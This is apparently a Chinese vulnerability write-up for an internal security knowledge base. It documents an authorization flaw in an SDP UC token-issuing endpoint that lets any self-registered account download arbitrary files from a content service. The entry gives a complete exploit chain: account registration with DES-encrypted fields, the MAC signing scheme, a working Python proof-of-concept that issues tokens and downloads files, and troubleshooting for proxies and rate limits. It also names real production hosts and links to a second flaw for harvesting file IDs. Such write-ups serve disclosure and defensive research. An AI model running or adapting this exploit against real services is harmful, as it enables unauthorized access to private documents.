# SDP UC cs_token 策略签发越权 → 内容服务任意 dentry 匿名下载

> 归类 unauthorized / high。
> 缺陷不在单个接口「漏鉴权」，而是**令牌签发端的授权模型缺失**：`/v1.1/cs_token` 只校验调用者令牌的签名有效，
> 不校验调用者与该 dentry 的归属关系；签出的 policy 里 `uid` 恒为 0、`role` 恒为 `user`（调用者身份根本不进 policy）。
> 下游内容服务 `/v0.1/download` 只验签（含 token/policy/expireAt 与 dentryId 的一致性），不验调用者身份。
> 于是「任意 dentry UUID + 任意 person 账号」= 匿名下载。

## 前置条件
1. 出口 IP 在目标 SDP 数据面准入名单内。实测独立 VPS 出口可直连；平台/企业 CONNECT 代理常 0 字节或 502（假阴性）。
   python 必须 `session.trust_env = False`，curl 必须 `--noproxy '*'`，必要时 `--resolve HOST:443:IP` 钉边缘保 SNI。
2. 目标前端公开的 `sdp-app-id`（站点 JS / 配置接口可取的公开常量，非凭据）。
3. 一个**自注册 person 账号**（唯一门槛是邮箱验证码，无组织/应用绑定、无任何授权）：
   - `POST /v1.1/sessions {"device_id":"<产品/浏览器/uuid>"}` → 201 `{"session_id","session_key"(8 字节 DES 密钥),"is_normal"}`
   - `POST /v1.1/person_accounts/actions/register_by_email`
     body：`{"session_id","email":"DES(session_key,邮箱)","password":"DES(session_key,MD5(pw+salt))","email_code":"<邮箱验证码>","email_verification_mode":0,"auto_login":true}`
     → 201 `{"account_id":"<DES>","account_type":"person","auth_verify_types":["EMAIL","PASSWORD"],"access_token","mac_key":"<DES>"}`
   - `account_id` / `mac_key` 都是同一 `session_key` 的 DES-ECB 密文，解出后 `mac_key` 为 10 字符明文。
   - 注意：**guest 令牌不行**，同一签发请求会 401 `UC/GUEST_ACCOUNT_UNAUTHORIZED`；person 自助注册是唯一门槛。
4. 一个目标 dentry UUID。同体系 `admin-gateway.sdp.cn.ndhy.com GET /v1.1/templates` 对匿名 guest 令牌会回
   13 条真实导入模板（template_id / 中文名 / `dentry_id` / creator_id），见 kb#718
   （`sdp-admin-gateway-guest-token-templates-unauth-read`）。由此构成「匿名拿 dentry UUID → 自助注册 person → 签发 policy → 非预期下载」完整链。

## 鉴权协议要点（复现必须按此实现）
```
管理/签发侧 MAC 头：
  Authorization: MAC id="<access_token>",nonce="<毫秒时间戳>:<8位A-Z0-9>",mac="<b64(HMAC-SHA256(mac_key明文, 签名串))>"
  签名串 = nonce + "\n" + "POST" + "\n" + "/v1.1/cs_token" + "\n" + <HOST 不带协议端口> + "\n"
  · nonce 每次唯一（重放被拒）；HOST 与 Host 头逐字一致；PATH 不带 query

签发：
  POST /v1.1/cs_token
  {"token_type":"DOWNLOAD_NORMAL_ID","dentry_id":"<任意 dentry uuid>","params":""}
  → 201 {"token":"prod_content_uc_gateway:<8位>:<32位 base64url>",
         "policy":"<b64>", "expire_at":"<毫秒时间戳>"}
  policy 解码 = {"dentryId":"<uuid>","uid":0,"role":"user","policyType":"download"}
  ← uid/role 是常量，调用者身份与资源归属都不进 policy

消费：
  GET /v0.1/download?dentryId=<uuid>&token=<token>&policy=<policy>&expireAt=<expire_at>
  （无 Cookie、无 Authorization）
```

## PoC（python3 + requests）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SDP UC /v1.1/cs_token → cs /v0.1/download 任意 dentry 下载
用法:
  UC_HOST=uc-gateway.<sdp-domain> CS_HOST=cs.<sdp-domain> \
  APP_ID=<前端公开 sdp-app-id> ACCESS_TOKEN=<person access_token> MAC_KEY=<10字符明文> \
  DENTRY_ID=<dentry uuid> python cs_token_download_poc.py
依赖: pip install requests
"""
import base64, hashlib, hmac, os, random, string, time, sys
import requests

UC_HOST = os.environ["UC_HOST"]          # 例 uc-gateway.<sdp-domain>
CS_HOST = os.environ["CS_HOST"]          # 例 cs.<sdp-domain>
APP_ID  = os.environ.get("APP_ID", "")   # 前端公开常量
TOKEN   = os.environ["ACCESS_TOKEN"]     # person 账号 access_token
MACKEY  = os.environ["MAC_KEY"]          # person 账号 mac_key 明文（10 字符）
DENTRY  = os.environ["DENTRY_ID"]
SLEEP   = float(os.environ.get("SLEEP", "4"))

S = requests.Session()
S.trust_env = False          # 必须：不走系统代理，否则常 0 字节/502
S.verify = False
S.headers.update({"User-Agent": "Mozilla/5.0", "sdp-app-id": APP_ID})
requests.packages.urllib3.disable_warnings()

def mac_auth(method, path, host, token, mackey):
    nonce = "%d:%s" % (int(time.time() * 1000),
                       "".join(random.choices(string.ascii_uppercase + string.digits, k=8)))
    sign = nonce + "\n" + method + "\n" + path + "\n" + host + "\n"
    mac = base64.b64encode(hmac.new(mackey.encode(), sign.encode(), hashlib.sha256).digest()).decode()
    return 'MAC id="%s",nonce="%s",mac="%s"' % (token, nonce, mac)

def issue(dentry):
    path = "/v1.1/cs_token"
    hdr = mac_auth("POST", path, UC_HOST, TOKEN, MACKEY)
    r = S.post("https://%s%s" % (UC_HOST, path), headers={"Authorization": hdr},
               json={"token_type": "DOWNLOAD_NORMAL_ID", "dentry_id": dentry, "params": ""}, timeout=25)
    print("[issue] %s -> %s %s" % (dentry, r.status_code, r.text[:400]))
    r.raise_for_status()
    return r.json()

def download(j, dentry, out):
    q = {"dentryId": dentry, "token": j["token"], "policy": j["policy"], "expireAt": j["expire_at"]}
    r = S.get("https://%s/v0.1/download" % CS_HOST, params=q, timeout=40)   # 无任何认证头
    print("[download] %s HTTP=%s len=%s type=%s head=%r md5=%s"
          % (dentry, r.status_code, len(r.content),
             r.headers.get("Content-Type"), r.content[:4], hashlib.md5(r.content).hexdigest()))
    if r.status_code == 200:
        open(out, "wb").write(r.content)
        print("  saved -> %s" % out)
    else:
        print("  body:", r.text[:300])
    return r

def main():
    j = issue(DENTRY)
    time.sleep(SLEEP)
    download(j, DENTRY, "dl_valid.bin")
    time.sleep(SLEEP)

    # 阴性对照（缺一不可，否则分不清「真验签」还是「兜底放行」）
    # 1) 伪签名：把 token 签名段替换成全 A
    bad = dict(j); parts = bad["token"].split(":")
    bad["token"] = ":".join(parts[:2] + ["A" * len(parts[-1])])
    download(bad, DENTRY, "dl_badtoken.bin"); time.sleep(SLEEP)
    # 2) 无 token
    r = S.get("https://%s/v0.1/download" % CS_HOST, params={"dentryId": DENTRY}, timeout=25)
    print("[no-token] %s %s" % (r.status_code, r.text[:200])); time.sleep(SLEEP)
    # 3) 随机 UUID + 合法签名
    j2 = issue("11111111-2222-4333-8444-555555555555"
               if False else DENTRY)  # 随机 UUID 需用同一发放流程单独签发，见正文
    # 4) 跨 dentry 复用 (token,policy)：用 A 的令牌请求 B 的 dentryId → 期望 403 SIGNATURE_INVALID
if __name__ == "__main__":
    main()
```

> 说明：上面脚本第 3/4 条对照建议按正文「判据」手写两发；随机 UUID 必须先走一次签发，否则无法区分
> 「签发端拒绝」与「内容服务找不到」。

## 判据（成立/证伪）
- **成立**：四条同时满足
  1. person 自助注册 201，拿到 access_token/mac_key（无审批）；
  2. 对**任意** dentry_id `POST /v1.1/cs_token` 201，policy 解出 `uid:0, role:"user"`；
  3. 无认证头 `GET /v0.1/download?...` 200，且回包是真实文档（`PK\x03\x04`、正确 Content-Type、可解包）；
  4. 阴性对照：伪签名 403 `CS/SIGNATURE_INVALID`、无 token 403 `CS/REQUIRE_SESSION`、随机 dentry 404
     `CS/DOWNLOAD_DENTRY_NOT_FOUND`、跨 dentry 复用 (token,policy) 403 `CS/SIGNATURE_INVALID`。
- **证伪**：签发端对不属于自己的 dentry 返回 403/404；或下载侧要求调用者 Cookie/Authorization；或 200 但内容为错误页/空文件。
- 注意：403 错误体回吐了服务端待签串模板
  `{"v1.1.1":"<expire>\n/v0.1/download/actions/direct?dentryId=<uuid>\nGET\n<policy json>…"}`，
  可作为确认签名口径的旁证（但不含密钥）。

## 影响边界（别夸大）
- 证明的是**读**：任意 dentry 的真实文件可下载；本轮仅以管理导入模板（非隐私）作证，
  未读取员工/用户私有文档，未做写侧探测。
- 签发端只给 `DOWNLOAD_NORMAL_ID` 类 policy；是否能签发上传/删除类 policy 未验证。

## 失败常见原因
- `401 UC/GUEST_ACCOUNT_UNAUTHORIZED`：用了 guest 令牌。必须 person 自助注册。
- person 注册 4xx：缺邮箱验证码 / email 与 password 未按 session_key 做 DES-ECB / 邮箱已被占用。
- MAC 计算不过：签名串顺序错（必须 `nonce\nPOST\n/v1.1/cs_token\nHOST\n`）、HOST 带端口/协议、nonce 重放。
- `403 CS/SIGNATURE_INVALID`：token/policy 与 URL 上的 dentryId 不一致（policy 里绑定 dentryId），不能张冠李戴。
- `403 CS/REQUIRE_SESSION`：URL 没带 token。
- 0 字节 / 挂起 / 502：出口 IP 不在 SDP 数据面准入名单，或流量走了 CONNECT 代理。
- 429 / 连接重置：间隔 <4s。

## 关联条目
- kb#718 `sdp-admin-gateway-guest-token-templates-unauth-read`：匿名 guest 读 `/v1.1/templates` 拿到 dentry_id 清单（本链的上游）。
- 同族资产的其他 task#13 条目：uc-sdk `pullCookie`/`getUserInfo` 未认证代理、tqdna 设备指纹伪造、admin-gateway 配置读取。
